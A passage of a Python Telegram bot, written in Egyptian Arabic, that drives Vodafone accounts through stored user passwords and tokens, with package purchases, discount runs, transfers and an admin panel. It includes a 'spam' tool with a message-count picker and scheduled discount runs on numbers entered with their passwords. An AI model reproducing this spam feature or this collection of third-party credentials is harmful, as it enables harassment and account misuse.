                await answer_callback(update, "⏳ العرض ده بيتنفّذ بالفعل، استنى النتيجة.", alert=True)
                return
            try:
                await typing(update)
                result = await purchase_flex_discount_offer(login_data, offers[idx])
            finally:
                release_action(user_id, "disc_offer")
            log_activity(user_id, "discount_exec", f"{idx} => {result.get('success')}")
            ctx_pop(user_id, "dash")
            await send_message(
                update, user_id, result.get("message", ""),
                InlineKeyboardMarkup([[back_button("sec_packages")], [back_button()]]),
            )
            return

        if data == "pkg_discount_book":
            user = get_user(user_id)
            if not user:
                await show_login_screen(update, user_id)
                return
            await action_discount_book(update, user_id, user["phone"])
            return

        if data.startswith("disc_book:"):
            idx = int(data.split(":")[1])
            await action_book_offer(update, user_id, idx)
            return

        if data == "pkg_flex260":
            user = get_user(user_id)
            if not user:
                await show_login_screen(update, user_id)
                return
            password = get_saved_password(user_id, user["phone"])
            if not password:
                await ensure_password(update, user_id, user["phone"], "flex260", {})
                return
            await action_flex260(update, user_id, user["phone"], password)
            return

        if data == "pkg_flex21000":
            await action_flex21000(update, user_id)
            return

        if data == "pkg_note":
            await action_note_loan(update, user_id)
            return

        if data == "pkg_note15":
            user = get_user(user_id)
            if not user:
                await show_login_screen(update, user_id)
                return
            password = get_saved_password(user_id, user["phone"])
            if not password:
                await ensure_password(update, user_id, user["phone"], "note15", {})
                return
            await action_note15(update, user_id, user["phone"], password)
            return

        if data == "pkg_riha":
            user = get_user(user_id)
            if not user:
                await show_login_screen(update, user_id)
                return
            password = get_saved_password(user_id, user["phone"])
            if not password:
                await ensure_password(update, user_id, user["phone"], "riha", {})
                return
            await action_riha(update, user_id, user["phone"], password)
            return

        if data == "pkg_365":
            await action_365(update, user_id)
            return

        if data.startswith("o365_buy:"):
            idx = int(data.split(":")[1])
            offers = ctx_get(user_id, "offers_365") or []
            user = get_user(user_id)
            if idx >= len(offers) or not user:
                await answer_callback(update, "العرض غير متاح.", alert=True)
                return
            await typing(update)
            if not claim_action(user_id, "o365_buy"):
                await answer_callback(update, "⏳ العرض ده بيتنفّذ بالفعل.", alert=True)
                return
            try:
                result = await activate_365_offer(user["access_token"], user["phone"], offers[idx]["id"])
            finally:
                release_action(user_id, "o365_buy")
            await send_message(
                update, user_id, result.get("message", ""),
                InlineKeyboardMarkup([[back_button("sec_packages")]]),
            )
            return

        if data == "pkg_dsl_discount":
            await action_dsl_discount(update, user_id)
            return

        if data.startswith("dsl_select:"):
            try:
                await action_dsl_select(update, user_id, int(data.split(":", 1)[1]))
            except (IndexError, ValueError):
                await answer_callback(update, "غير متاح.", alert=True)
            return

        if data.startswith("dsl_activate_ok:"):
            try:
                await action_dsl_activate(update, user_id, int(data.split(":", 1)[1]))
            except (IndexError, ValueError):
                await answer_callback(update, "غير متاح.", alert=True)
            return

        if data == "pkg_gifts":
            await action_gifts(update, user_id)
            return

        if data.startswith("gift_buy:"):
            idx = int(data.split(":")[1])
            gifts = ctx_get(user_id, "gifts") or []
            user = get_user(user_id)
            if idx >= len(gifts) or not user:
                await answer_callback(update, "الهدية غير متاحة.", alert=True)
                return
            await typing(update)
            if not claim_action(user_id, "gift_buy"):
                await answer_callback(update, "⏳ الهدية دي بتتفعّل بالفعل.", alert=True)
                return
            try:
                result = await purchase_gift(user["access_token"], user["phone"], gifts[idx]["id"])
            finally:
                release_action(user_id, "gift_buy")
            await send_message(
                update, user_id, result.get("message", ""),
                InlineKeyboardMarkup([[back_button("sec_packages")]]),
            )
            return

        if data == "pkg_autorenew":
            await action_autorenew(update, user_id)
            return

        if data == "pkg_rollover":
            await action_rollover(update, user_id)
            return

        # ---------------- العيلة ----------------
        if data == "fam_dashboard":
            await action_family_dashboard(update, user_id)
            return

        if data == "fam_invite":
            await start_family_invite(update, user_id)
            return

        if data == "fam_flying":
            await start_family_flying(update, user_id)
            return

        if data == "fam_accept":
            await start_family_accept(update, user_id)
            return

        if data == "fam_cancel":
            await start_family_cancel(update, user_id)
            return

        if data == "fam_remove":
            await start_family_remove(update, user_id)
            return

        if data == "fam_quota":
            await start_family_quota(update, user_id)
            return

        if data == "fam_add2days":
            await action_family_add2days(update, user_id)
            return

        if data == "fam_catalog":
            await action_family_catalog(update, user_id)
            return

        if data.startswith("pct:"):
            await handle_fam_invite_pct(update, user_id, data.split(":")[1], get_state_data(user_id))
            return

        if data.startswith("fpct:"):
            await handle_fam_flying_pct(update, user_id, data.split(":")[1], get_state_data(user_id))
            return

        if data.startswith("fcount:"):
            await handle_fam_flying_count(update, user_id, data.split(":")[1], get_state_data(user_id))
            return

        if data.startswith("qpct:"):
            await handle_fam_quota_pct(update, user_id, data.split(":")[1], get_state_data(user_id))
            return

        # ---------------- الإنترنت ----------------
        if data in ("net_plus", "net_extreme", "net_apps"):
            await show_internet_packages(update, user_id, data.split("_")[1])
            return

        if data == "net_mi":
            await action_mi_second_month(update, user_id)
            return

        if data == "mi_activate":
            await action_mi_activate(update, user_id)
            return

        if data == "net_usage":
            await action_usage_report(update, user_id)
            return

        if data == "net_existing":
            await action_existing_internet(update, user_id)
            return

        if data == "net_cancel":
            await action_existing_internet(update, user_id)
            return

        if data.startswith("net_buy:"):
            parts = data.split(":")
            if len(parts) >= 3:
                kind = parts[1]
                try:
                    idx = int(parts[2])
                except Exception:
                    await answer_callback(update, "❌ بيانات غير صحيحة.", alert=True)
                    return
                packages = ctx_get(user_id, f"pkgs_{kind}") or []
                if idx >= len(packages):
                    await answer_callback(update, "الباقة غير متاحة.", alert=True)
                    return
                pkg = packages[idx]
                price = f"\n💰 السعر: *{pkg['price']} ج.م*" if pkg.get("price") else ""
                await show_confirm(
                    update,
                    user_id,
                    "تفعيل باقة إنترنت",
                    f"📦 الباقة: *{str(pkg.get('name',''))[:40]}*{price}",
                    f"net_ok:{kind}:{idx}",
                    "sec_internet",
                )
            return

        if data.startswith("net_ok:"):
            parts = data.split(":")
            if len(parts) >= 3:
                try:
                    idx = int(parts[2])
                except Exception:
                    await answer_callback(update, "❌ بيانات غير صحيحة.", alert=True)
                    return
                await action_internet_buy(update, user_id, parts[1], idx)
            return

        if data.startswith("net_cancel:"):
            await action_net_cancel(update, user_id, int(data.split(":")[1]))
            return

        # ---------------- الخط والرصيد ----------------
        if data == "line_report":
            await action_line_report(update, user_id)
            return

        if data == "line_balance":
            await action_line_balance(update, user_id)
            return

        if data == "line_flexprofile":
            await action_line_flex_profile(update, user_id)
            return

        if data == "line_loyalty":
            await action_line_loyalty(update, user_id)
            return

        if data == "line_insights":
            await action_line_insights(update, user_id)
            return

        if data == "line_info":
            await action_line_info(update, user_id)
            return

        if data == "line_subs":
            await action_line_subs(update, user_id)
            return

        if data.startswith("sub_cancel_ok:"):
            await action_sub_cancel(update, user_id, int(data.split(":")[1]))
            return

        if data.startswith("sub_cancel:"):
            await action_sub_cancel_ask(update, user_id, int(data.split(":")[1]))
            return

        if data == "line_due":
            await action_line_due(update, user_id)
            return

        if data == "line_moneyback":
            await action_moneyback(update, user_id)
            return

        if data.startswith("mb_exec:"):
            try:
                index = int(data.split(":")[1])
            except (IndexError, ValueError):
                index = 0
            await action_mb_exec(update, user_id, index)
            return

        # ---------------- MoneyBack: استعلام / استرجاع / حجز ----------------
        if data == "mb:home":
            await action_moneyback(update, user_id)
            return

        if data.startswith("mb:list:"):
            try:
                page = int(data.split(":")[2])
            except (IndexError, ValueError):
                page = 0
            await action_mb_list(update, user_id, page)
            return

        if data == "mb:refund":
            await action_mb_refund(update, user_id)
            return

        if data.startswith("mb:do:"):
            await action_mb_do(update, user_id, data.split(":", 2)[2])
            return

        if data.startswith("mb:eta:"):
            await action_mb_eta(update, user_id, data.split(":", 2)[2])
            return

        if data.startswith("mb:ok:"):
            await action_mb_ok(update, user_id, data.split(":", 2)[2])
            return

        if data == "mb:book":
            await action_mb_book(update, user_id)
            return

        if data.startswith("mb:pkg:"):
            await action_mb_pkg(update, user_id, data.split(":", 2)[2])
            return

        if data.startswith("mb:slot:"):
            parts = data.split(":", 3)
            if len(parts) == 4:
                await action_mb_slot(update, user_id, parts[2], parts[3])
            return

        if data.startswith("mb:bookok:"):
            parts = data.split(":", 3)
            if len(parts) == 4:
                await action_mb_bookok(update, user_id, parts[2], parts[3])
            return

        if data == "mb:bookings":
            await action_mb_bookings(update, user_id)
            return

        if data.startswith("mb:edit:"):
            await action_mb_edit(update, user_id, data.split(":", 2)[2])
            return

        if data.startswith("mb:reslot:"):
            parts = data.split(":", 3)
            if len(parts) == 4:
                await action_mb_reslot(update, user_id, parts[2], parts[3])
            return

        if data.startswith("mb:cancelok:"):
            await action_mb_cancelok(update, user_id, data.split(":", 2)[2])
            return

        if data.startswith("mb:cancel:"):
            await action_mb_cancel(update, user_id, data.split(":", 2)[2])
            return

        if data == "line_transfer":
            await start_transfer(update, user_id)
            return

        if data.startswith("amt:"):
            await handle_transfer_amount(update, user_id, data.split(":")[1], get_state_data(user_id))
            return

        if data == "line_flextransfer":
            await start_flextransfer(update, user_id)
            return

        if data == "line_recharge":
            await start_recharge(update, user_id)
            return

        if data == "recharge_self":
            data_state = get_state_data(user_id)
            card = data_state.get("card")
            user = get_user(user_id)
            if not card or not user:
                await show_main_menu(update, user_id)
                return
            clear_state(user_id)
            await do_recharge(update, user_id, card, user["phone"])
            return

        if data == "line_fakka":
            await send_message(
                update, user_id,
                "🎫 *كروت الفكة والمارد*\n━━━━━━━━━━━━━━━━━━\n"
                "اختار الكارت اللي عايزه (بيتخصم من رصيدك) 👇",
                build_cards_menu(),
            )
            return

        if data.startswith("card_buy:"):
            card_id = data.split(":", 1)[1]
            card_name = CARD_NAMES.get(card_id, card_id)
            await show_confirm(
                update,
                user_id,
                "شراء كارت",
                f"🎫 الكارت: *{card_name}*\n💰 هيتخصم سعره من رصيدك.",
                f"card_ok:{card_id}",
                "line_fakka",
            )
            return

        if data.startswith("card_ok:"):
            card_id = data.split(":", 1)[1]
            await action_buy_card(update, user_id, card_id)
            return

        if data == "line_calls":
            await action_call_history(update, user_id)
            return

        if data == "line_pass":
            await start_change_password(update, user_id)
            return

        if data == "line_stop":
            await start_stop_line(update, user_id)
            return

        if data.startswith("stop_ok:"):
            nid = data.split(":", 1)[1]
            await execute_stop_line(update, user_id, nid)
            return

        # ---------------- الأدوات ----------------
        if data == "tool_chat":
            await start_live_chat_flow(update, user_id)
            return

        if data == "chat_poll":
            await action_chat_poll(update, user_id)
            return

        if data == "chat_close":
            CHAT_SESSIONS.pop(user_id, None)
            await send_message(update, user_id, "🚪 تم إغلاق الشات.", build_main_menu(user_id))
            return

        if data == "tool_truecaller":
            await start_truecaller(update, user_id)
            return

        if data == "tool_wallet":
            await start_wallet(update, user_id)
            return

        if data == "tool_spam":
            await start_spam(update, user_id)
            return

        if data.startswith("spamc:"):
            await handle_spam_count(update, user_id, data.split(":")[1], get_state_data(user_id))
            return

        if data == "spam_stop":
            stop_spam(user_id)
            await answer_callback(update, "⏹️ جاري الإيقاف...", alert=False)
            return

        if data == "tool_verification":
            await action_verification(update, user_id)
            return

        # ---------------- الملف الشخصي ----------------
        if data == "profile_view":
            await action_profile_view(update, user_id)
            return

        if data == "profile_name":
            await action_profile_name(update, user_id)
            return

        if data == "profile_email":
            await action_profile_email(update, user_id)
            return

        if data == "profile_birth":
            await action_profile_birth(update, user_id)
            return

        if data == "profile_gender":
            await action_profile_gender(update, user_id)
            return

        if data == "profile_avatar":
            await action_profile_avatar(update, user_id)
            return

        if data == "profile_save":
            await action_profile_save(update, user_id)
            return

        if data.startswith("profile_gender:"):
            await handle_profile_gender(update, user_id, data.split(":", 1)[1])
            return

        if data.startswith("profile_avatar:"):
            await handle_profile_avatar(update, user_id, data.split(":", 1)[1])
            return

        # ---------------- الحساب ----------------
        if data == "acc_numbers":
            await action_account_numbers(update, user_id)
            return

        if data == "acc_login":
            set_state(user_id, "login_phone")
            await send_message(
                update, user_id,
                "➕ *إضافة حساب جديد*\n━━━━━━━━━━━━━━━━━━\nابعت رقم فودافون (11 رقم):",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data == "acc_sub":
            await action_subscription_status(update, user_id)
            return

        if data == "acc_trial":
            await action_trial(update, user_id)
            return

        if data == "acc_history":
            await action_my_history(update, user_id)
            return

        if data == "acc_ref":
            await action_referral(update, user_id)
            return

        if data == "acc_logout":
            await action_logout(update, user_id)
            return

        if data == "pay_cash":
            await start_user_payment(update, user_id)
            return

        # ---------------- لوحة الإدارة ----------------
        if data == "admin_panel":
            await show_admin_panel(update, user_id)
            return

        if not is_admin(user_id):
            await answer_callback(update, "⛔ غير مصرح.", alert=True)
            return

        if data == "admin_stats":
            await show_admin_stats(update, user_id)
            return

        if data == "admin_users":
            await show_admin_users(update, user_id, 0)
            return

        if data.startswith("admin_users_p:"):
            await show_admin_users(update, user_id, int(data.split(":")[1]))
            return

        if data.startswith("admin_user:"):
            await show_admin_user_detail(update, user_id, int(data.split(":")[1]))
            return

        if data.startswith("admin_user_sub:"):
            tid = int(data.split(":")[1])
            expiry = add_subscription(tid, days=30, plan="paid")
            admin_log("SUB_ADD", f"{tid} +30d (detail)")
            await answer_callback(update, "✅ +30 يوم", alert=False)
            try:
                await update.get_bot().send_message(
                    chat_id=tid,
                    text=(
                        "💎 *تم تفعيل اشتراكك 30 يوم!*\n"
                        f"ينتهي: {expiry.strftime('%Y-%m-%d %H:%M')}"
                    ),
                    parse_mode=ParseMode.MARKDOWN,
                )
            except Exception:
                pass
            await show_admin_user_detail(update, user_id, tid)
            return

        if data.startswith("admin_user_ban:"):
            tid = int(data.split(":")[1])
            if is_user_banned(tid):
                unban_user(tid)
                await answer_callback(update, "✅ تم رفع الحظر", alert=False)
            else:
                ban_user(tid, "admin panel")
                await answer_callback(update, "🚫 تم الحظر", alert=False)
            await show_admin_user_detail(update, user_id, tid)
            return

        if data.startswith("admin_user_del:"):
            tid = int(data.split(":")[1])
            await show_confirm(
                update,
                user_id,
                "حذف بيانات مستخدم",
                f"🗑️ هيتم حذف جلسة المستخدم `{tid}` وكل أرقامه وكلمات مروره المحفوظة.\n"
                "⚠️ مفيش رجوع بعد التأكيد.",
                f"admin_user_del_ok:{tid}",
                "admin_users",
            )
            return

        if data.startswith("admin_user_del_ok:"):
            tid = int(data.split(":")[1])
            with get_db_connection() as conn:
                conn.execute("DELETE FROM saved_numbers WHERE telegram_id = ?", (tid,))
                conn.execute("DELETE FROM saved_tokens WHERE user_id = ?", (tid,))
                conn.execute("DELETE FROM saved_passwords WHERE telegram_id = ?", (tid,))
                conn.commit()
            delete_user(tid)
            admin_log("USER_DEL", str(tid))
            await answer_callback(update, "🗑️ تم الحذف", alert=False)
            await show_admin_users(update, user_id, 0)
            return

        if data == "admin_backup":
            await send_db_backup(update, user_id)
            return

        if data == "admin_subs":
            await show_admin_subs(update, user_id, show_all=False)
            return

        if data == "admin_subs_all":
            await show_admin_subs(update, user_id, show_all=True)
            return

        if data == "admin_sub_new":
            set_state(user_id, "admin_add_sub")
            await send_message(
                update, user_id,
                "➕ *إضافة اشتراك*\nابعت: `ID عدد_الأيام`\nمثال: `123456789 30`",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data.startswith("admin_sub_add:"):
            tid = int(data.split(":")[1])
            expiry = add_subscription(tid, days=30, plan="paid")
            await answer_callback(update, "✅ تم", alert=False)
            try:
                await update.get_bot().send_message(
                    chat_id=tid,
                    text=f"💎 *تم تفعيل اشتراكك 30 يوم!*\nينتهي: {expiry.strftime('%Y-%m-%d %H:%M')}",
                    parse_mode=ParseMode.MARKDOWN,
                )
            except Exception:
                pass
            await show_admin_subs(update, user_id, show_all=True)
            return

        if data.startswith("admin_sub_pause:"):
            tid = int(data.split(":")[1])
            ok = pause_subscription(tid)
            await answer_callback(update, "⏸️ تم الإيقاف" if ok else "❌ مش ممكن", alert=not ok)
            await show_admin_subs(update, user_id, show_all=True)
            return

        if data.startswith("admin_sub_resume:"):
            tid = int(data.split(":")[1])
            ok = resume_subscription(tid)
            await answer_callback(update, "▶️ تم التشغيل" if ok else "❌ مش ممكن", alert=not ok)
            await show_admin_subs(update, user_id, show_all=True)
            return

        if data.startswith("admin_sub_del:"):
            tid = int(data.split(":")[1])
            remove_subscription(tid)
            await show_admin_subs(update, user_id, show_all=True)
            return

        if data.startswith("admin_sub_ext:"):
            tid = int(data.split(":")[1])
            add_subscription(tid, days=30, plan="paid")
            await answer_callback(update, "✅ +30 يوم", alert=False)
            await show_admin_subs(update, user_id, show_all=True)
            return

        if data == "admin_trials":
            await show_admin_trials(update, user_id)
            return

        if data.startswith("admin_trial_del:"):
            tid = int(data.split(":")[1])
            with get_db_connection() as conn:
                conn.execute("DELETE FROM trial_users WHERE telegram_id = ?", (tid,))
                conn.execute("DELETE FROM subscriptions WHERE telegram_id = ? AND plan = 'trial'", (tid,))
                conn.commit()
            await show_admin_trials(update, user_id)
            return

        if data == "admin_payments":
            await show_admin_payments(update, user_id)
            return

        if data == "admin_pay_all":
            reqs = list_payment_requests("all")
            lines = [f"📜 *كل طلبات الدفع* ({len(reqs)})", "━━━━━━━━━━━━━━━━━━"]
            for r in reqs[:20]:
                icon = {"pending": "🟡", "approved": "🟢", "rejected": "🔴"}.get(r["status"], "⚪")
                lines.append(f"{icon} #{r['id']} — `{r['telegram_id']}` — {r['amount']} — {r['status']}")
            await send_message(
                update, user_id, "\n".join(lines),
                InlineKeyboardMarkup([[InlineKeyboardButton("🔙 رجوع", callback_data="admin_payments")]]),
            )
            return

        if data.startswith("admin_pay_ok:"):
            await approve_payment(update, user_id, int(data.split(":")[1]), True)
            return

        if data.startswith("admin_pay_no:"):
            await approve_payment(update, user_id, int(data.split(":")[1]), False)
            return

        if data == "admin_ui":
            await show_admin_ui(update, user_id, 0)
            return

        if data.startswith("admin_ui_p:"):
            await show_admin_ui(update, user_id, int(data.split(":")[1]))
            return

        if data.startswith("admin_ui_on:"):
            key = data.split(":", 1)[1]
            set_ui_mode(key, UI_MODE_ON)
            await show_admin_ui(update, user_id)
            return

        if data.startswith("admin_ui_soon:"):
            key = data.split(":", 1)[1]
            set_ui_mode(key, UI_MODE_SOON)
            await show_admin_ui(update, user_id)
            return

        if data.startswith("admin_ui_off:"):
            key = data.split(":", 1)[1]
            set_ui_mode(key, UI_MODE_OFF)
            await show_admin_ui(update, user_id)
            return

        if data.startswith("admin_ui_rename:"):
            key = data.split(":", 1)[1]
            set_state(user_id, "admin_ui_label", key=key)
            await send_message(
                update, user_id,
                f"✏️ ابعت الاسم الجديد للعنصر `{key}`:",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data == "admin_ui_reset":
            with get_db_connection() as conn:
                conn.execute("DELETE FROM ui_settings")
                conn.commit()
            await answer_callback(update, "♻️ تم إعادة الضبط", alert=False)
            await show_admin_ui(update, user_id)
            return

        if data == "admin_fixed":
            await show_admin_fixed(update, user_id)
            return

        if data == "admin_fixed_add":
            set_state(user_id, "admin_add_fixed")
            await send_message(
                update, user_id,
                "➕ *إضافة خصم مثبّت*\nابعت: `الرقم كلمة_المرور`\nمثال: `01012345678 mypass123`",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data == "admin_fixed_runall":
            await run_all_fixed_now(update, user_id)
            return

        if data == "admin_fixed_log":
            items = list_fixed_discounts()
            lines = ["📜 *سجل تنفيذ الخصومات*", "━━━━━━━━━━━━━━━━━━"]
            if not items:
                lines.append("ℹ️ مفيش أرقام.")
            for it in items:
                lines.append(
                    f"• `{it['phone']}` — {it.get('execution_count',0)}/{it.get('max_executions',2)}\n"
                    f"   {it.get('last_run') or 'لم يُنفّذ'} → {(it.get('last_result') or '—')[:60]}"
                )
            await send_message(
                update, user_id, "\n".join(lines),
                InlineKeyboardMarkup([[InlineKeyboardButton("🔙 رجوع", callback_data="admin_fixed")]]),
            )
            return

        if data.startswith("admin_fixed_toggle:"):
            phone = data.split(":", 1)[1]
            state_now = toggle_fixed_discount(phone)
            await answer_callback(update, "🟢 شغّال" if state_now else "🔴 متوقف", alert=False)
            await show_admin_fixed(update, user_id)
            return

        if data.startswith("admin_fixed_del:"):
            phone = data.split(":", 1)[1]
            remove_fixed_discount(phone)
            await show_admin_fixed(update, user_id)
            return

        if data == "admin_broadcast":
            await start_admin_broadcast(update, user_id)
            return

        if data == "admin_bc_go":
            bc_text = get_state_data(user_id).get("text")
            clear_state(user_id)
            if not bc_text:
                await answer_callback(update, "❌ مفيش رسالة جاهزة للبث.", alert=True)
                return
            await execute_admin_broadcast(update, user_id, bc_text)
            return

        if data == "admin_join":
            await show_admin_join(update, user_id)
            return

        if data == "admin_join_toggle":
            cur = get_setting("force_join_enabled", "0")
            set_setting("force_join_enabled", "0" if cur == "1" else "1")
            await show_admin_join(update, user_id)
            return

        if data == "admin_join_add":
            set_state(user_id, "admin_add_channel")
            await send_message(
                update, user_id,
                "➕ ابعت يوزر القناة (مثال: `@mychannel`) أو ID رقمي:",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data.startswith("admin_join_del:"):
            ch = data.split(":", 1)[1]
            channels = [c for c in get_json_setting("force_join_channels", []) if c != ch]
            set_json_setting("force_join_channels", channels)
            await show_admin_join(update, user_id)
            return

        if data == "admin_maintenance":
            await show_admin_maintenance(update, user_id)
            return

        if data == "admin_maint_toggle":
            cur = get_setting("maintenance_mode", "0")
            set_setting("maintenance_mode", "0" if cur == "1" else "1")
            await show_admin_maintenance(update, user_id)
            return

        if data == "admin_maint_msg":
            set_state(user_id, "admin_maintenance_msg")
            await send_message(
                update, user_id,
                "✏️ ابعت رسالة الصيانة الجديدة:",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data == "admin_ban":
            await show_admin_ban(update, user_id)
            return

        if data == "admin_ban_add":
            set_state(user_id, "admin_ban_id")
            await send_message(
                update, user_id,
                "🚫 ابعت ID المستخدم اللي عايز تحظره:",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data == "admin_unban_add":
            set_state(user_id, "admin_unban_id")
            await send_message(
                update, user_id,
                "✅ ابعت ID المستخدم اللي عايز ترفع الحظر عنه:",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data.startswith("admin_unban:"):
            tid = int(data.split(":")[1])
            unban_user(tid)
            await show_admin_ban(update, user_id)
            return

        if data == "admin_admins":
            await show_admin_admins(update, user_id)
            return

        if data == "admin_admin_add":
            set_state(user_id, "admin_add_admin")
            await send_message(
                update, user_id,
                "👑 ابعت ID المستخدم اللي عايز تخليه أدمن:",
                InlineKeyboardMarkup([[cancel_button()]]),
            )
            return

        if data.startswith("admin_admin_del:"):
            aid = int(data.split(":")[1])
            if remove_admin(aid):
                await answer_callback(update, "🗑️ تم الإزالة", alert=False)
            else:
                await answer_callback(update, "❌ مش ممكن إزالة المالك", alert=True)
            await show_admin_admins(update, user_id)
            return

        if data == "admin_logs":
            await show_admin_logs(update, user_id)
            return

        if data == "admin_settings":
            await show_admin_settings(update, user_id)
            return

        if data == "admin_free_toggle":
            set_free_mode(not is_free_mode())
            await show_admin_settings(update, user_id)
            return

        # ---------------- غير معروف ----------------
        await answer_callback(update, "⚠️ الزر ده غير متاح حالياً.", alert=False)
        await show_main_menu(update, user_id)

    except Exception as exc:  # noqa: BLE001
        logger.exception(f"on_callback error [{data}]: {exc}")
        try:
            await answer_callback(update, f"❌ خطأ: {str(exc)[:120]}", alert=True)
        except Exception:
            pass
        try:
            await send_message(
                update, user_id,
                f"❌ حصل خطأ غير متوقع.\n`{str(exc)[:150]}`",
                build_main_menu(user_id),
            )
        except Exception:
            pass
    finally:
        auto_answer_task.cancel()
        # لو العملية سريعة ولسه ما اتردش على الـ callback، نقفل السبينر فوراً
        if id(query) not in _ANSWERED_CALLBACK_IDS:
            await answer_callback(update, "")
        _ANSWERED_CALLBACK_IDS.discard(id(query))


# ==============================================================================
#  القسم 8 : تشغيل التطبيق (Main Bootstrap)
# ==============================================================================


# ==============================================================================
#  8.1  تنفيذ هدايا ORA (بعد استلام كلمة المرور)
# ==============================================================================
@single_flight("ora")
async def action_ora_exec(update: Update, user_id: int, phone: str, password: str) -> None:
    await typing(update)
    await send_message(update, user_id, "🎁 جاري تفعيل 6 هدايا فودافون...")
    result = await redeem_vodafone_gifts(phone, password, 6)
    await send_message(
        update, user_id, result.get("message", ""),
        InlineKeyboardMarkup([[back_button("sec_packages")]]),
    )


# ==============================================================================
#  8.2  معالج الأخطاء العام
# ==============================================================================
ERROR_ALERT_LAST: Dict[str, float] = {}
ERROR_ALERT_WINDOW = 90.0


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    """يسجّل الأخطاء، يطمّن المستخدم، وينبّه المالك (مع منع تكرار التنبيه)."""
    err = context.error
    logger.error(f"Unhandled error: {err}", exc_info=err)

    # تنبيه المالك — مرة واحدة كل 90 ثانية لنفس نوع الخطأ
    try:
        key = f"{type(err).__name__}:{str(err)[:70]}"
        now_ts = time.time()
        if OWNER_ID and now_ts - ERROR_ALERT_LAST.get(key, 0.0) >= ERROR_ALERT_WINDOW:
            ERROR_ALERT_LAST[key] = now_ts
            tb_tail = "".join(
                traceback.format_exception(type(err), err, err.__traceback__)
            )[-1200:]
            who = ""
            if isinstance(update, Update) and update.effective_user:
                who = f"\n👤 المستخدم: {update.effective_user.id}"
            await context.bot.send_message(
                chat_id=OWNER_ID,
                text=f"🚨 خطأ في البوت\n{type(err).__name__}{who}\n\n{tb_tail}",
            )
    except Exception:
        pass

    try:
        if isinstance(update, Update) and update.effective_chat:
            await context.bot.send_message(
                chat_id=update.effective_chat.id,
                text="⚠️ حصل خطأ مؤقت. جرّب تاني أو اضغط /start",
            )
    except Exception:
        pass


# ==============================================================================
#  8.3  أوامر البوت في تليجرام
# ==============================================================================
async def post_init(app: Application) -> None:
    """بيتنفّذ بعد تهيئة التطبيق: أوامر البوت + تشغيل الجدولة."""
    try:
        await app.bot.set_my_commands(
            [
                BotCommand("start", "🏠 القائمة الرئيسية"),
                BotCommand("admin", "👑 لوحة الإدارة"),
                BotCommand("profile", "👤 ملفي الشخصي"),
                BotCommand("balance", "🧾 تفاصيل الرصيد"),
                BotCommand("points", "🎁 نقاط فودافون"),
                BotCommand("id", "🆔 عرض الـ ID"),
                BotCommand("cancel", "❌ إلغاء العملية"),
                BotCommand("help", "ℹ️ المساعدة"),
            ]
        )
    except Exception as exc:  # noqa: BLE001
        logger.warning(f"set_my_commands failed: {exc}")

    # نحفظ يوزر البوت عشان روابط الدعوة
    try:
        me = await app.bot.get_me()
        if me and me.username:
            set_setting("bot_username", me.username)
            logger.info(f"🤖 البوت: @{me.username}")
    except Exception as exc:  # noqa: BLE001
        logger.warning(f"get_me failed: {exc}")

    # تشغيل محرك الجدولة في الخلفية
    asyncio.create_task(scheduler_loop(app))
    logger.info("✅ ULTIMATE VODAFONE BOT جاهز للعمل")


# ==============================================================================
#  8.4  نقطة البداية
# ==============================================================================
def build_application() -> Application:
    builder = (
        ApplicationBuilder()
        .token(BOT_TOKEN)
        .concurrent_updates(True)
        .read_timeout(30)
        .write_timeout(30)
        .connect_timeout(20)
        .pool_timeout(20)
    )
    # بول اتصالات أكبر لتحمّل الضغط (متاح في PTB 20.6+ ونتجاهله بهدوء في الإصدارات الأقدم)
    for method_name, value in (
        ("connection_pool_size", 48),
        ("get_updates_read_timeout", 40),
    ):
        if hasattr(builder, method_name):
            builder = getattr(builder, method_name)(value)
    app = builder.build()

    # الأوامر
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("profile", cmd_profile))
    app.add_handler(CommandHandler("balance", cmd_balance))
    app.add_handler(CommandHandler("points", cmd_points))

    # الأزرار
    app.add_handler(CallbackQueryHandler(on_callback))

    # الرسائل النصية
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    # الأخطاء
    app.add_error_handler(error_handler)
    return app


async def _run_application(app: Application) -> None:
    """تشغيل يدوي كامل مع إيقاف رشيق عند SIGTERM/SIGINT (systemd / Docker / Termux)."""
    stop_event = asyncio.Event()

    def _request_stop(reason: str) -> None:
        if not stop_event.is_set():
            logger.info("🛑 طلب إيقاف البوت (%s)...", reason)
            stop_event.set()

    loop = asyncio.get_running_loop()
    for sig_name in ("SIGINT", "SIGTERM", "SIGBREAK"):
        sig = getattr(signal, sig_name, None)
        if sig is None:
            continue
        try:
            loop.add_signal_handler(sig, _request_stop, sig_name)
        except (NotImplementedError, RuntimeError, ValueError):
            # Windows وبعض بيئات أندرويد مش بتدعم add_signal_handler
            try:
                signal.signal(
                    sig,
                    lambda *_a, _name=sig_name: loop.call_soon_threadsafe(_request_stop, _name),
                )
            except Exception:
                pass

    await app.initialize()

    # ملاحظة مهمة: PTB ما بينفّذش post_init في التشغيل اليدوي، فبننفّذه بنفسنا
    await post_init(app)

    await app.start()
    if app.updater is not None:
        await app.updater.start_polling(
            drop_pending_updates=True,
            allowed_updates=["message", "callback_query"],
        )
    logger.info("🚀 البوت بدأ الاستقبال (polling)")

    try:
        await stop_event.wait()
    finally:
        logger.info("🛑 جاري إيقاف البوت...")
        try:
            if app.updater is not None and app.updater.running:
                await app.updater.stop()
        except Exception:
            pass
        try:
            await app.stop()
        except Exception:
            pass
        try:
            await app.shutdown()
        except Exception:
            pass
        await close_aiohttp_session()
        logger.info("✅ تم الإيقاف بنجاح")


_INSTANCE_LOCK_SOCKET: Optional[socket.socket] = None


def _instance_lock_port() -> int:
    """بورت محلي ثابت ومشتق من توكن البوت لمنع تشغيل نسختين بالخطأ."""
    digest = hashlib.sha256(BOT_TOKEN.encode()).hexdigest()
